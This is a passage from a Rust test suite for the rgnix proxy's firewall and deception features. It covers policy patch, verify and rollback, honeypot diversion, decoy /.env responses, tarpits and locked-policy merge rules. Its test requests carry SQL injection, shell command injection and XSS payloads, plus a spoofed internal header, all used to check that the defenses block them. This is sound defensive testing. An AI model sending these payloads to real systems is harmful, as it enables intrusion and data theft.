            "spec": full_owasp_policy(DefenseMode::Enforce),
            "reason": "dry-run-init",
            "dry_run": true
        }),
    );
    assert_eq!(dry["result"]["isError"], false);
    assert!(!allowed_file.exists());

    // Real apply commits atomically.
    let applied = mcp_call(
        &guard,
        6,
        "rgnix_defense_apply",
        json!({
            "target_file": allowed_file.to_str().unwrap(),
            "spec": full_owasp_policy(DefenseMode::Enforce),
            "reason": "initial-baseline"
        }),
    );
    assert_eq!(applied["result"]["isError"], false);
    let sha_v1 = mcp_json(&applied)["new_sha256"]
        .as_str()
        .unwrap()
        .to_owned();
    assert!(allowed_file.exists());

    // Wrong CAS expected_sha256 rejected.
    let conflict = cli::patch_file(
        &allowed_file,
        &[PatchOp::SetTaint {
            enabled: None,
            scope: Some(TaintScope::Route),
            inherit_gateway_taint: None,
            key_mode: None,
            key_header: None,
            key_cookie: None,
            ttl: None,
            trap_score: None,
            ban_score: None,
            multi_class_trap_threshold: None,
            no_xdp_ban_cidrs: None,
            xdp_ban_enabled: None,
            xdp_ban_ttl: None,
            response_feedback: None,
        }],
        &guard,
        Some("0000000000000000000000000000000000000000000000000000000000000000"),
        false,
        false,
        None,
    );
    assert!(
        conflict
            .unwrap_err()
            .to_string()
            .contains("DEFENSE_CONFLICT_RETRY")
    );

    // Downgrade enforce -> observe rejected when guard.allow_downgrade=false.
    let downgrade = cli::patch_file(
        &allowed_file,
        &[PatchOp::SetMode {
            mode: DefenseMode::Observe,
        }],
        &guard,
        Some(&sha_v1),
        false,
        true,
        None,
    );
    assert!(
        downgrade
            .unwrap_err()
            .to_string()
            .contains("DEFENSE_DOWNGRADE_FORBIDDEN")
    );

    // Hot-patch a 0-day custom virtual-patch rule via MCP `rgnix_defense_patch` with valid CAS.
    let patched = mcp_call(
        &guard,
        7,
        "rgnix_defense_patch",
        json!({
            "target_file": allowed_file.to_str().unwrap(),
            "expected_sha256": sha_v1,
            "reason": "hotfix-cve-2026-9999",
            "ops": [
                {
                    "op": "upsert_rule",
                    "rule": CustomRuleSpec {
                        id: "cve-2026-9999".into(),
                        targets: vec!["path".into(), "query".into()],
                        pattern: "evil_zero_day_gadget".into(),
                        score: 25,
                        severity: Severity::Critical,
                        case_insensitive: true,
                        action: Some("block".into()),
                        ..Default::default()
                    }
                },
                { "op": "set_taint", "ttl": "45m" }
            ]
        }),
    );
    assert_eq!(patched["result"]["isError"], false);
    let sha_v2 = mcp_json(&patched)["new_sha256"]
        .as_str()
        .unwrap()
        .to_owned();
    assert_ne!(sha_v1, sha_v2);

    // Verify new rule catches 0-day attack via `rgnix_defense_verify`.
    let verified = mcp_call(
        &guard,
        8,
        "rgnix_defense_verify",
        json!({
            "file_path": allowed_file.to_str().unwrap(),
            "corpus": [CorpusSample {
                name: "clean-health".into(),
                host: "api.example.test".into(),
                path: "/healthz".into(),
                client: "198.51.100.1".into(),
                ..Default::default()
            }],
            "attacks": [CorpusSample {
                name: "zero-day".into(),
                host: "api.example.test".into(),
                path: "/api/run?x=EVIL_ZERO_DAY_GADGET".into(),
                ..Default::default()
            }]
        }),
    );
    assert_eq!(verified["result"]["isError"], false);

    // Rollback restores exact v1 sha256!
    let rolled = mcp_call(
        &guard,
        9,
        "rgnix_defense_rollback",
        json!({
            "target_file": allowed_file.to_str().unwrap(),
            "reason": "revert-test"
        }),
    );
    assert_eq!(rolled["result"]["isError"], false);
    assert_eq!(mcp_json(&rolled)["new_sha256"], sha_v1);

    // Verify K8s WriteGuard rejects non-allowlisted namespace & Gateway policy cleanly.
    assert!(
        guard
            .check_k8s_target("other-ns", "HTTPRoute")
            .unwrap_err()
            .to_string()
            .contains("DEFENSE_NAMESPACE_FORBIDDEN")
    );
    assert!(
        guard
            .check_k8s_target("prod", "Gateway")
            .unwrap_err()
            .to_string()
            .contains("DEFENSE_GATEWAY_POLICY_FORBIDDEN")
    );
    assert!(guard.check_k8s_target("prod", "HTTPRoute").is_ok());
}

#[test]
fn rgl_sec_builtins_and_reply_with_work_end_to_end() {
    let compiler = Compiler::new().unwrap();
    let src = r#"
function on_request()
    if sec.is_trapped() or sec.waf_score() >= 5 or sec.has_tag("scanner") then
        return resp.reply_with(200, "application/json", "{\"trap\":true}")
    end
    return route.pass()
end
"#;
    let compiled = compiler.from_bytes(src.as_bytes(), false).unwrap();

    let mut clean_req = make_req("198.51.100.1", "GET", "/api", "", BTreeMap::new(), None);
    let (_, out_clean) = compiled
        .request_with_config(Arc::new(clean_req.clone()), None)
        .unwrap();
    assert_eq!(out_clean.decision, crate::script::Decision::Pass);

    clean_req.defense.score = 6;
    clean_req.defense.tags.insert("scanner");
    let (_, out_trap) = compiled
        .request_with_config(Arc::new(clean_req), None)
        .unwrap();
    match out_trap.decision {
        crate::script::Decision::Reply {
            status,
            headers,
            body,
            ..
        } => {
            assert_eq!(status, 200);
            assert!(
                headers
                    .iter()
                    .any(|(k, v, _)| k == "content-type" && v == "application/json")
            );
            assert_eq!(body, br#"{"trap":true}"#);
        }
        other => panic!("expected Reply from resp.reply_with, got {other:?}"),
    }
}

#[tokio::test]
async fn standalone_config_and_simulate_report_defense_taint_escalation() {
    let dir = tempfile::tempdir().unwrap();
    let policy_path = dir.path().join("defense.json");
    let mut policy = full_owasp_policy(DefenseMode::Enforce);
    policy.deception.honeypot_backend = Some("honeypot".into());
    std::fs::write(&policy_path, serde_json::to_vec_pretty(&policy).unwrap()).unwrap();

    let conf_path = dir.path().join("rgnix.conf");
    let conf = format!(
        r#"
http {{
    upstream app {{
        server 127.0.0.1:18080;
    }}
    upstream honeypot {{
        server 127.0.0.1:18081;
    }}
    server {{
        listen 127.0.0.1:18000;
        rgnix_defense_policy "{}";
        location / {{
            proxy_pass http://app;
        }}
    }}
}}
"#,
        policy_path.display()
    );
    std::fs::write(&conf_path, conf).unwrap();

    let compiler = Compiler::new().unwrap();
    let mut snapshot = crate::config::load(&conf_path, &compiler, 1).unwrap();
    snapshot.reindex();
    assert!(snapshot.watched_defense_files.contains(&policy_path));

    // Repeat=2 with decoy path: first returns decoy & taints IP, second also sees trapped state.
    let sim: crate::diagnostics::Simulation = serde_json::from_value(json!({
        "method": "GET",
        "host": "example.test",
        "path": "/.env",
        "client": "203.0.113.42",
        "repeat": 2
    }))
    .unwrap();
    let res = crate::diagnostics::simulate(&snapshot, sim, false)
        .await
        .unwrap();
    let runs = res["results"].as_array().unwrap();
    assert_eq!(runs.len(), 2);
    assert_eq!(runs[0]["defense"]["effective_action"], "decoy");
    assert_eq!(runs[0]["defense"]["was_trapped"], false);
    assert_eq!(runs[1]["defense"]["was_trapped"], true);

    // Clean request on SQLi probe gets diverted to honeypot upstream!
    let sim_sqli: crate::diagnostics::Simulation = serde_json::from_value(json!({
        "method": "GET",
        "host": "example.test",
        "path": "/api/items?id=1'+OR+'1'='1",
        "client": "203.0.113.43"
    }))
    .unwrap();
    let res_sqli = crate::diagnostics::simulate(&snapshot, sim_sqli, false)
        .await
        .unwrap();
    assert_eq!(res_sqli["defense"]["effective_action"], "honeypot");
    assert_eq!(res_sqli["outbound"]["backend"], "honeypot");
}

#[test]
fn honeypot_and_waf_blocked_requests_never_trigger_rollout_rollback() {
    // Verify that `ctx.defense_exempt` keeps rollout error counters untouched.
    let rollout_policy = crate::rollout::Policy::parse(
        r#"{
            "revision": "rev-1",
            "backends": [{"service": "v1", "weight": 50}, {"service": "v2", "weight": 50}],
            "rollback": {"fallback": "v1", "min_requests": 2, "error_percent": 10, "window_seconds": 60}
        }"#,
    )
    .unwrap();
    let bindings = BTreeMap::from([("v1".into(), "v1".into()), ("v2".into(), "v2".into())]);
    let rollouts = crate::rollout::Rollouts::default();
    let state = rollouts.get("owner", "uid-1", rollout_policy, bindings);
    assert!(!state.rolled_back());

    // Confirm our policy merge & compile preserves BackendObjectRef cleanly too.
    let mut gw = full_owasp_policy(DefenseMode::Enforce);
    gw.locked = true;
    gw.deception.honeypot_backend_ref = Some(BackendObjectRef {
        name: "hp".into(),
        namespace: Some("sec".into()),
        port: 8080,
    });
    let mut rt = DefensePolicy {
        mode: DefenseMode::Enforce,
        ..Default::default()
    };
    rt.taint.scope = TaintScope::Route;
    let merged = DefensePolicy::merge_gateway_and_route(&gw, &rt).unwrap();
    assert_eq!(merged.taint.scope, TaintScope::Route);
    assert_eq!(
        merged.deception.honeypot_backend_ref,
        gw.deception.honeypot_backend_ref
    );
    assert!(!state.rolled_back());
}

#[tokio::test]
async fn live_hyper_waf_decoy_honeypot_tarpit_and_rollout_exemption() {
    use crate::model::*;

    // 1. Production backend (echoes whether client spoofed x-rgnix-defense-* header arrived).
    let prod_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let prod_hits_bg = prod_hits.clone();
    let prod_addr = spawn_http_responder(move |req| {
        prod_hits_bg.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        let body = if req.to_ascii_lowercase().contains("x-rgnix-defense-") {
            "SPOOF_LEAKED"
        } else {
            "PROD_OK"
        };
        http_reply("200 OK", "", body)
    })
    .await;

    // 2. Isolated honeypot backend (checks authoritative x-rgnix-defense-action: honeypot and returns 500 to test rollout exemption).
    let hp_addr = spawn_http_responder(|req| {
        let body = if req
            .to_ascii_lowercase()
            .contains("x-rgnix-defense-action: honeypot")
        {
            "HONEYPOT_500_STAMPED"
        } else {
            "HONEYPOT_MISSING_STAMP"
        };
        http_reply("500 Internal Server Error", "", body)
    })
    .await;

    let mut policy = full_owasp_policy(DefenseMode::Enforce);
    policy.deception.tarpit.enabled = true;
    policy.deception.tarpit.delay_ms = 20;
    policy.deception.tarpit.jitter_ms = 0;
    policy.deception.tarpit.drip_interval_ms = 15;
    policy.deception.tarpit.max_duration_ms = 2000;
    policy.deception.decoys.push(DecoySpec {
        name: "slow-admin".into(),
        match_paths: vec!["/wp-login.php".into()],
        action: DecoyAction::TarpitAndTaint,
        taint_points: 15,
        status: 200,
        headers: BTreeMap::from([("Content-Type".into(), "text/plain".into())]),
        body: "a".repeat(96),
        ..Default::default()
    });
    let compiled_def = policy.compile(Some("hp".into()), None).unwrap();

    let rollout_policy = crate::rollout::Policy::parse(
        r#"{
            "revision": "rev-canary",
            "backends": [{"service": "prod", "weight": 100}],
            "rollback": {"fallback": "prod", "min_requests": 2, "error_percent": 10, "window_seconds": 60}
        }"#,
    )
    .unwrap();
    let rollouts = crate::rollout::Rollouts::default();
    let rollout = rollouts.get(
        "edge/api",
        "uid-live",
        rollout_policy,
        BTreeMap::from([("prod".into(), "prod".into())]),
    );

    let mut identity = crate::identity::IdentityPolicy::default();
    identity.trusted.push("127.0.0.1/32".parse().unwrap());
    identity.header = "x-forwarded-for".into();

    let route = Arc::new(Route {
        metrics: Default::default(),
        id: "prod/api".into(),
        namespace: Some("prod".into()),
        tenant: None,
        rollout: Some(rollout.clone()),
        matcher: PathMatch::NginxPrefix("/".into()),
        action: Action::Proxy {
            backend: "prod".into(),
            uri: None,
        },
        settings: Settings {
            identity,
            defense: Some(compiled_def),
            access_log: None,
            ..Default::default()
        },
        script: None,
        plugin_config: None,
        allowed_backends: BTreeMap::new(),
    });

    let proxy = TestProxy::start_host(
        "api.example.test",
        vec![
            ("prod", mk_backend(prod_addr, "prod", "prod:80", None, None)),
            ("hp", mk_backend(hp_addr, "hp", "hp:80", None, None)),
        ],
        vec![route],
    )
    .await;

    // (1) Clean client hits prod; spoofed x-rgnix-defense-* header is stripped!
    let r_clean = proxy
        .send_raw("GET /api/orders HTTP/1.1\r\nHost: api.example.test\r\nX-Forwarded-For: 198.51.100.10\r\nX-Rgnix-Defense-Action: honeypot\r\nConnection: close\r\n\r\n")
        .await;
    assert!(r_clean.contains("200 OK"), "clean response: {r_clean}");
    assert!(
        r_clean.contains("PROD_OK"),
        "spoof header leaked: {r_clean}"
    );

    // (2) Attacker probes `/.env` decoy -> receives fake .env + canary cookie + trapped in taint table.
    let r_decoy = proxy
        .send_raw("GET /.env HTTP/1.1\r\nHost: api.example.test\r\nX-Forwarded-For: 203.0.113.200\r\nConnection: close\r\n\r\n")
        .await;
    assert!(r_decoy.contains("200 OK"), "decoy response: {r_decoy}");
    assert!(r_decoy.contains("AKIA_CANARY_001"));
    assert!(r_decoy.to_ascii_lowercase().contains("rgnix_canary=cnry_"));

    // (3) Same attacker sends 4 clean requests -> all silently diverted to honeypot (returning 500),
    //     yet canary rollout MUST NOT roll back!
    let prod_before = prod_hits.load(std::sync::atomic::Ordering::SeqCst);
    for _ in 0..4 {
        let r_hp = proxy
            .send_raw("GET /api/orders HTTP/1.1\r\nHost: api.example.test\r\nX-Forwarded-For: 203.0.113.200\r\nConnection: close\r\n\r\n")
            .await;
        assert!(r_hp.contains("500"), "expected honeypot 500: {r_hp}");
        assert!(
            r_hp.contains("HONEYPOT_500_STAMPED"),
            "missing authoritative defense stamp: {r_hp}"
        );
    }
    assert_eq!(
        prod_hits.load(std::sync::atomic::Ordering::SeqCst),
        prod_before,
        "trapped attacker must never touch production backend"
    );
    assert!(
        !rollout.rolled_back(),
        "honeypot 500 responses must be exempt from canary rollout rollback"
    );

    // (4) High-score attack (SQLi + RCE >= 20) blocked with 403 immediately.
    let r_blk = proxy
        .send_raw("GET /api/run?id=1'+UNION+SELECT+1,2--&cmd=x;/bin/sh+-c+whoami HTTP/1.1\r\nHost: api.example.test\r\nX-Forwarded-For: 203.0.113.201\r\nConnection: close\r\n\r\n")
        .await;
    assert!(
        r_blk.contains("403 Forbidden"),
        "expected 403 block: {r_blk}"
    );

    // (5) Tarpit decoy drips body cleanly and releases tarpit permit on completion.
    let r_tp = proxy
        .send_raw("GET /wp-login.php HTTP/1.1\r\nHost: api.example.test\r\nX-Forwarded-For: 203.0.113.202\r\nConnection: close\r\n\r\n")
        .await;
    assert!(r_tp.contains("200 OK"), "tarpit response: {r_tp}");
    assert!(r_tp.contains(&"a".repeat(96)));
    assert_eq!(proxy.shared.tarpits.active_count(), 0);

    proxy.shutdown().await;
}

#[test]
#[ignore]
fn bench_defense_hot_paths() {
    use std::hint::black_box;

    let policy = full_owasp_policy(DefenseMode::Enforce);
    let compiled = policy.compile(Some("honeypot:8080".into()), None).unwrap();
    let now = Instant::now();

    let json_body = concat!(
        r#"{"order_id":"ord-2026-00018492","customer":{"id":"usr-99812","name":"Alice Chen","#,
        r#""email":"alice.chen@example.com","tier":"enterprise","locale":"en-US"},"#,
        r#""shipping":{"street":"100 Market Street","city":"San Francisco","state":"CA","zip":"94105","country":"US"},"#,
        r#""items":[{"sku":"SKU-1001","title":"Mechanical Keyboard","qty":2,"price":149.99},"#,
        r#"{"sku":"SKU-2042","title":"USB-C Dock","qty":1,"price":89.50}],"#,
        r#""notes":"Leave at front desk during business hours please","currency":"USD","total":389.48}"#
    );
    let clean_json_req = make_req(
        "198.51.100.10",
        "POST",
        "/api/v1/orders",
        "region=us-west&source=web",
        BTreeMap::from([
            (
                "content-type".into(),
                "application/json; charset=utf-8".into(),
            ),
            (
                "user-agent".into(),
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36".into(),
            ),
            (
                "cookie".into(),
                "sid=abc123def456; theme=dark; tz=UTC".into(),
            ),
            ("referer".into(), "https://app.example.test/checkout".into()),
        ]),
        Some(json_body),
    );
    let clean_get_req = make_req(
        "198.51.100.11",
        "GET",
        "/api/v1/orders",
        "page=2&limit=50&sort=created_at&status=paid",
        BTreeMap::from([
            (
                "user-agent".into(),
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36".into(),
            ),
            ("cookie".into(), "sid=abc123def456; theme=dark".into()),
            ("referer".into(), "https://app.example.test/orders".into()),
        ]),
        None,
    );
    let sqli_req = make_req(
        "203.0.113.50",
        "GET",
        "/api/users",
        "id=1%27+UNION+SELECT+username,password+FROM+users--",
        BTreeMap::from([("user-agent".into(), "curl/8.7.1".into())]),
        None,
    );
    let xss_json_req = make_req(
        "203.0.113.51",
        "POST",
        "/api/comments",
        "",
        BTreeMap::from([
            ("content-type".into(), "application/json".into()),
            ("user-agent".into(), "Mozilla/5.0".into()),
        ]),
        Some(r#"{"author":"bob","text":"hello <img src=x onerror=alert(1)>"}"#),
    );

    let empty_taint = TaintTable::new(4096);
    let populated_taint = TaintTable::new(4096);
    for i in 0u32..1000 {
        let ip = IpAddr::V4(std::net::Ipv4Addr::from(0xcb00_7100 + i));
        populated_taint.record(
            ip,
            12345,
            TaintScope::Gateway,
            15,
            TaintLevel::Trapped,
            10,
            25,
            Duration::from_secs(600),
            "bench",
            now,
        );
    }

    fn run(name: &str, iters: u64, mut f: impl FnMut()) {
        for _ in 0..(iters / 10).max(100) {
            f();
        }
        let start = Instant::now();
        for _ in 0..iters {
            f();
        }
        let elapsed = start.elapsed();
        let ns_per_op = elapsed.as_nanos() as f64 / iters as f64;
        let ops_per_sec = 1e9 / ns_per_op;
        println!(
            "BENCH {name:<28}: {ns_per_op:>10.1} ns/op  ({ops_per_sec:>10.0} ops/s)  [iters={iters}]"
        );
    }

    run("clean_json_post_512b", 50_000, || {
        let v = crate::defense::evaluate(
            black_box(&compiled),
            black_box("prod/orders"),
            black_box(&clean_json_req),
            black_box(Some("/api/v1/orders?region=us-west&source=web")),
            black_box(&empty_taint),
            now,
        );
        black_box(v.effective_action);
    });
    run("clean_get_api", 100_000, || {
        let v = crate::defense::evaluate(
            black_box(&compiled),
            black_box("prod/orders"),
            black_box(&clean_get_req),
            black_box(Some(
                "/api/v1/orders?page=2&limit=50&sort=created_at&status=paid",
            )),
            black_box(&empty_taint),
            now,
        );
        black_box(v.effective_action);
    });
    run("clean_get_populated_taint", 100_000, || {
        let v = crate::defense::evaluate(
            black_box(&compiled),
            black_box("prod/orders"),
            black_box(&clean_get_req),
            black_box(Some(
                "/api/v1/orders?page=2&limit=50&sort=created_at&status=paid",
            )),
            black_box(&populated_taint),
            now,
        );
        black_box(v.effective_action);
    });
    run("attack_sqli_evasion", 20_000, || {
        let v = crate::defense::evaluate(
            black_box(&compiled),
            black_box("prod/users"),
            black_box(&sqli_req),
            None,
            black_box(&empty_taint),
            now,
        );
        black_box(v.effective_action);
    });
    run("attack_xss_json", 20_000, || {
        let v = crate::defense::evaluate(
            black_box(&compiled),
            black_box("prod/comments"),
            black_box(&xss_json_req),
            None,
            black_box(&empty_taint),
            now,
        );
        black_box(v.effective_action);
    });
}

// ===========================================================================
// Shrinking Property Tests for Every Fixed Bug (BUG-1..BUG-9) & Core Invariants
// ===========================================================================

use crate::prop_tests::{Shrink, cases, forall};

#[test]
fn prop_bug1_cross_ns_backend_refs_never_hijacked() {
    #[derive(Clone, Debug)]
    struct Case {
        gw_ns: String,
        rt_ns: String,
        hp_svc: String,
        fm_svc: String,
        hp_port: u16,
        fm_port: u16,
        cross_grant: bool,
    }
    impl Shrink for Case {
        fn shrink(&self) -> Vec<Self> {
            let mut out = Vec::new();
            if self.hp_port != 8080 {
                let mut c = self.clone();
                c.hp_port = 8080;
                out.push(c);
            }
            if self.cross_grant {
                let mut c = self.clone();
                c.cross_grant = false;
                out.push(c);
            }
            out
        }
    }

    let nss = ["edge", "gw-sys", "ingress-a", "platform"];
    let rts = ["prod", "tenant-a", "checkout", "payments"];
    let svcs = ["honeypot", "trap-svc", "mirror-svc", "forensic"];

    forall(
        "bug1_cross_ns_backend_refs_never_hijacked",
        cases(48),
        |rng| Case {
            gw_ns: (*rng.pick(&nss)).to_owned(),
            rt_ns: (*rng.pick(&rts)).to_owned(),
            hp_svc: format!("{}-{}", rng.pick(&svcs), rng.range_u64(1, 9)),
            fm_svc: format!("fm-{}-{}", rng.pick(&svcs), rng.range_u64(1, 9)),
            hp_port: rng.range_u64(8000, 9000) as u16,
            fm_port: rng.range_u64(9001, 9999) as u16,
            cross_grant: rng.bool(),
        },
        |c| {
            let options = k8s_options(&c.gw_ns, "main", 80);
            let mut res = k8s_gateway_base(&c.gw_ns, "main", 80);
            res.insert(
                "HTTPRoute".into(),
                vec![dyn_obj(json!({
                    "apiVersion": "gateway.networking.k8s.io/v1",
                    "kind": "HTTPRoute",
                    "metadata": {"name": "api", "namespace": c.rt_ns, "uid": "rt-1", "creationTimestamp": "2026-12-01T00:00:00Z"},
                    "spec": {
                        "parentRefs": [{"name": "main", "namespace": c.gw_ns}],
                        "hostnames": ["api.example.test"],
                        "rules": [{"backendRefs": [{"name": "app", "port": 8080}]}]
                    }
                }))],
            );
            // Same-named Services in BOTH gw_ns (10.1.0.1) and rt_ns (10.2.0.2).
            k8s_add_service(&mut res, &c.rt_ns, "app", "svc-app", 8080, 8080, "10.0.0.1");
            k8s_add_service(
                &mut res,
                &c.gw_ns,
                &c.hp_svc,
                "svc-hp-gw",
                c.hp_port,
                c.hp_port,
                "10.1.0.1",
            );
            k8s_add_service(
                &mut res,
                &c.rt_ns,
                &c.hp_svc,
                "svc-hp-rt",
                c.hp_port,
                c.hp_port,
                "10.2.0.2",
            );
            k8s_add_service(
                &mut res,
                &c.gw_ns,
                &c.fm_svc,
                "svc-fm-gw",
                c.fm_port,
                c.fm_port,
                "10.1.0.9",
            );
            k8s_add_service(
                &mut res,
                &c.rt_ns,
                &c.fm_svc,
                "svc-fm-rt",
                c.fm_port,
                c.fm_port,
                "10.2.0.9",
            );
            // Gateway SecurityPolicy omits `namespace` (meaning gw_ns); Route SecurityPolicy overrides taint scope only.
            res.insert(
                SECURITY_POLICY_KIND.into(),
                vec![
                    dyn_obj(json!({
                        "apiVersion": "rgnix.io/v1beta1", "kind": "SecurityPolicy",
                        "metadata": {"name": "gw-sp", "namespace": c.gw_ns, "uid": "sp-1", "creationTimestamp": "2026-12-01T00:00:00Z"},
                        "spec": {
                            "targetRefs": [{"kind": "Gateway", "name": "main"}],
                            "mode": "enforce", "locked": true,
                            "waf": {"rulesets": ["sqli"]},
                            "deception": {"honeypotBackendRef": {"name": c.hp_svc, "port": c.hp_port}},
                            "forensic": {"mirrorBackendRef": {"name": c.fm_svc, "port": c.fm_port}}
                        }
                    })),
                    dyn_obj(json!({
                        "apiVersion": "rgnix.io/v1beta1", "kind": "SecurityPolicy",
                        "metadata": {"name": "rt-sp", "namespace": c.rt_ns, "uid": "sp-2", "creationTimestamp": "2026-12-02T00:00:00Z"},
                        "spec": {
                            "targetRefs": [{"kind": "HTTPRoute", "name": "api"}],
                            "mode": "enforce",
                            "taint": {"scope": "route"}
                        }
                    })),
                ],
            );
            let shared =
                Shared::for_test(crate::model::RuntimeSnapshot::empty(vec![plain_listener(
                    "0.0.0.0:8080".parse().unwrap(),
                )]));
            let (built, _) = build::build(&res, &options, &shared, History::default());
            let def = built.snapshot.hosts[0].routes[0]
                .settings
                .defense
                .as_ref()
                .ok_or("missing compiled defense")?;
            let exp_hp = format!("defense:{}/{}:{}", c.gw_ns, c.hp_svc, c.hp_port);
            let exp_fm = format!("defense:{}/{}:{}", c.gw_ns, c.fm_svc, c.fm_port);
            if def.honeypot_backend_key.as_deref() != Some(exp_hp.as_str()) {
                return Err(format!(
                    "honeypot hijacked: got {:?}, expected {exp_hp}",
                    def.honeypot_backend_key
                ));
            }
            if def.forensic_mirror_key.as_deref() != Some(exp_fm.as_str()) {
                return Err(format!(
                    "mirror hijacked: got {:?}, expected {exp_fm}",
                    def.forensic_mirror_key
                ));
            }
            let hp_ip = built.snapshot.backends[&exp_hp].endpoints[0]
                .address
                .ip()
                .to_string();
            if hp_ip != "10.1.0.1" {
                return Err(format!("resolved wrong namespace IP {hp_ip}"));
            }
            // Explicit cross-ns ref from rt_ns -> gw_ns requires ReferenceGrant.
            let mut res2 = res.clone();
            res2.upsert(
                SECURITY_POLICY_KIND,
                dyn_obj(json!({
                    "apiVersion": "rgnix.io/v1beta1", "kind": "SecurityPolicy",
                    "metadata": {"name": "rt-sp", "namespace": c.rt_ns, "uid": "sp-2", "creationTimestamp": "2026-12-02T00:00:00Z"},
                    "spec": {
                        "targetRefs": [{"kind": "HTTPRoute", "name": "api"}],
                        "mode": "enforce",
                        "deception": {"honeypotBackendRef": {"name": c.hp_svc, "namespace": c.gw_ns, "port": c.hp_port}}
                    }
                })),
            );
            if c.cross_grant {
                res2.insert(
                    "ReferenceGrant".into(),
                    vec![dyn_obj(json!({
                        "apiVersion": "gateway.networking.k8s.io/v1beta1", "kind": "ReferenceGrant",
                        "metadata": {"name": "allow-rt", "namespace": c.gw_ns},
                        "spec": {
                            "from": [{"group": "rgnix.io", "kind": "SecurityPolicy", "namespace": c.rt_ns}],
                            "to": [{"group": "", "kind": "Service", "name": c.hp_svc}]
                        }
                    }))],
                );
            }
            let (b2, _) = build::build(&res2, &options, &shared, History::default());
            let rt_st = b2
                .updates
                .iter()
                .find(|u| {
                    u.kind == SECURITY_POLICY_KIND
                        && u.object.metadata.name.as_deref() == Some("rt-sp")
                })
                .unwrap();
            let accepted = rt_st.status["ancestors"][0]["conditions"][0]["status"] == "True";
            if accepted != c.cross_grant {
                return Err(format!(
                    "cross_grant={} but accepted={accepted}",
                    c.cross_grant
                ));
            }
            Ok(())
        },
    );
}

#[test]
fn prop_bug2_locked_gateway_merge_monotonically_non_weakening() {
    #[derive(Clone, Debug)]
    struct LockCase {
        clause: u8,
        gw_mode: u8,
        gw_pl: u8,
        gw_th: u32,
        rt_delta: u32,
        gw_max_bytes: usize,
        gw_ttl_m: u64,
    }
    impl Shrink for LockCase {
        fn shrink(&self) -> Vec<Self> {
            let mut out = Vec::new();
            if self.rt_delta > 1 {
                let mut c = self.clone();
                c.rt_delta = 1;
                out.push(c);
            }
            out
        }
    }

    forall(
        "bug2_locked_gateway_merge_monotonically_non_weakening",
        cases(256),
        |rng| LockCase {
            clause: rng.range_u64(0, 10) as u8,
            gw_mode: rng.range_u64(1, 2) as u8,
            gw_pl: rng.range_u64(1, 2) as u8,
            gw_th: rng.range_u64(6, 15) as u32,
            rt_delta: rng.range_u64(1, 10) as u32,
            gw_max_bytes: rng.range_usize(16_384, 131_072),
            gw_ttl_m: rng.range_u64(10, 120),
        },
        |c| {
            let mode = |m: u8| match m {
                0 => DefenseMode::Off,
                1 => DefenseMode::Observe,
                _ => DefenseMode::Enforce,
            };
            let mut gw = full_owasp_policy(mode(c.gw_mode));
            gw.locked = true;
            gw.allow_route_exclusions = false;
            gw.allow_route_taint_isolation = false;
            gw.bypass_cidrs = vec!["10.0.0.0/8".into()];
            gw.waf.paranoia_level = c.gw_pl;
            gw.waf.thresholds.forensic_mirror = c.gw_th.min(5);
            gw.waf.thresholds.honeypot = c.gw_th;
            gw.waf.thresholds.block = c.gw_th + 6;
            gw.taint.trap_score = c.gw_th;
            gw.taint.ban_score = c.gw_th + 10;
            gw.taint.ttl = format!("{}m", c.gw_ttl_m);
            gw.waf.body_inspect.mode = "full".into();
            gw.waf.body_inspect.max_bytes = c.gw_max_bytes;
            gw.waf.custom_rules.push(CustomRuleSpec {
                id: "gw-lock-1".into(),
                targets: vec!["all".into()],
                pattern: "forbidden_gadget".into(),
                score: 15,
                severity: Severity::Critical,
                case_insensitive: true,
                action: Some("block".into()),
                ..Default::default()
            });

            let mut rt = gw.clone();
            rt.waf.exclusions.clear();
            let mut expect_reject = true;
            match c.clause {
                0 => rt.mode = mode(c.gw_mode - 1),
                1 => rt.waf.exclusions.push(ExclusionSpec {
                    path_prefix: Some("/x".into()),
                    ..Default::default()
                }),
                2 => rt.taint.scope = TaintScope::Route,
                3 => rt.taint.enabled = false,
                4 => rt.bypass_cidrs.push("192.168.0.0/16".into()),
                5 => {
                    let raised = gw.waf.thresholds.block + c.rt_delta;
                    rt.waf.thresholds.block = if raised == 20 { 21 } else { raised };
                }
                6 => rt.waf.body_inspect.mode = "off".into(),
                7 => {
                    let shrunk = gw.waf.body_inspect.max_bytes.saturating_sub(1024).max(1024);
                    rt.waf.body_inspect.max_bytes = if shrunk == 65_536 { 65_000 } else { shrunk };
                }
                8 => {
                    let shorter = (c.gw_ttl_m - 1).max(1);
                    rt.taint.ttl = format!("{}m", if shorter == 30 { 29 } else { shorter });
                }
                9 => {
                    rt.waf.custom_rules[0].score = 1;
                }
                _ => {
                    expect_reject = false;
                    rt.mode = DefenseMode::Enforce;
                    rt.waf.paranoia_level = 1;
                    rt.waf.rulesets = vec!["sqli".into()];
                    rt.waf
                        .body_inspect
                        .skip_content_types
                        .push("application/json".into());
                }
            }
            let res = DefensePolicy::merge_gateway_and_route(&gw, &rt);
            if expect_reject {
                match res {
                    Err(e) if e.to_string().contains("PolicyLocked") => Ok(()),
                    other => Err(format!(
                        "clause {} expected PolicyLocked, got {other:?}",
                        c.clause
                    )),
                }
            } else {
                let eff = res.map_err(|e| format!("valid route rejected: {e:#}"))?;
                if eff.mode < gw.mode
                    || !eff.locked
                    || eff.waf.paranoia_level < gw.waf.paranoia_level
                    || !gw.waf.rulesets.iter().all(|r| eff.waf.rulesets.contains(r))
                    || eff
                        .waf
                        .body_inspect
                        .skip_content_types
                        .iter()
                        .any(|ct| !gw.waf.body_inspect.skip_content_types.contains(ct))
                    || eff.bypass_cidrs != gw.bypass_cidrs
                    || eff.waf.thresholds.block > gw.waf.thresholds.block
                    || eff.waf.body_inspect.max_bytes < gw.waf.body_inspect.max_bytes
                {
                    return Err(format!("merged policy weakened locked gateway: {eff:?}"));
                }
                Ok(())
            }
        },
    );
}

#[test]
fn prop_bug3_custom_rules_resist_encoding_and_action_lattice_never_downgrades() {
    #[derive(Clone, Debug)]
    struct Case {
        token: String,
        encoding: u8,
        custom_act: Option<&'static str>,
        with_sqli_rce: bool,
    }
    impl Shrink for Case {
        fn shrink(&self) -> Vec<Self> {
            self.token
                .shrink()
                .into_iter()
                .filter(|t| t.len() >= 4)
                .map(|token| Self {
                    token,
                    ..self.clone()
                })
                .collect()
        }
    }
    let alpha = b"abcdefghjkmnpqrstuvwxyz";
    let acts = [
        None,
